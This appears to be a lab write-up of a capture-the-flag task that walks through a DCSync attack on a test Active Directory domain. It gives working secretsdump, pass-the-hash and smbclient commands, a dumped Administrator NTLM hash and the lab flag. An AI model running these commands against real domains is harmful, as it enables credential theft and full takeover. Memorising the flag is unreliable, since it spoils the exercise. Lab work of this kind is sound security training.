# Task 4 — DCSync Attack

**Goal:** abuse AD replication rights to pull every password hash in the
domain — including Administrator — without running code on the DC, then
use the Administrator NTLM hash to authenticate via Pass-the-Hash.

The entry point was already known from Task 2's discoveries:
`svc_backup`'s description read *"Backup Service Account - Has DCSync
rights"*, and its password (`Password1`) was already cracked via
Kerberoasting in the earlier project.

**1. Run the DCSync attack:**

```bash
impacket-secretsdump 'pentestlab.local/svc_backup:Password1@192.168.56.20' -just-dc
```

- `-just-dc` — performs the DRSUAPI-based replication attack only
  (skips local SAM/LSA dumping, which requires local file/registry
  access this account doesn't have). Impacket impersonates a domain
  controller and asks the real DC to "replicate" account secrets to it
  — the exact same legitimate protocol real DCs use to sync with each
  other (MS-DRSR), which is why this generates no obviously malicious
  event like code execution would.

**Result:** every domain account's NTLM hash, including:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b817733bdc947930b700cc2e567fb3ad:::
```

The last hex string before the triple-colon is the Administrator's NTLM
hash.

**2. Verify Pass-the-Hash authentication works — no plaintext password
needed, since NTLM accepts the hash itself as proof of knowledge:**

```bash
crackmapexec smb 192.168.56.20 -u Administrator -H 'b817733bdc947930b700cc2e567fb3ad'
```

- `-H` — supplies an NTLM hash in place of `-p` (password); `crackmapexec`
  performs NTLM authentication directly with the hash

Output included `(Pwn3d!)`, confirming full Administrator access.

**3. Access the Administrator-only share:**

```bash
smbclient //192.168.56.20/AdminProof -U 'Administrator' --pw-nt-hash -c 'get flag.txt'
```

- `--pw-nt-hash` — tells `smbclient` that the value entered at the
  password prompt is an NTLM hash, not a plaintext password, and to
  authenticate accordingly (the hash was entered interactively at the
  `Password for [WORKGROUP\Administrator]:` prompt)

`AdminProof` had been access-denied to every other account tried
throughout this whole engagement (including local admin `svc_backup` and
authenticated `svc_app`) — confirming it is genuinely restricted to the
Administrator account itself.

**Flag:** `FLAG_M2_T4{720d1ee8dff44fb50405480f1599512bdde8c20e956c98e14c4985bc653a}`
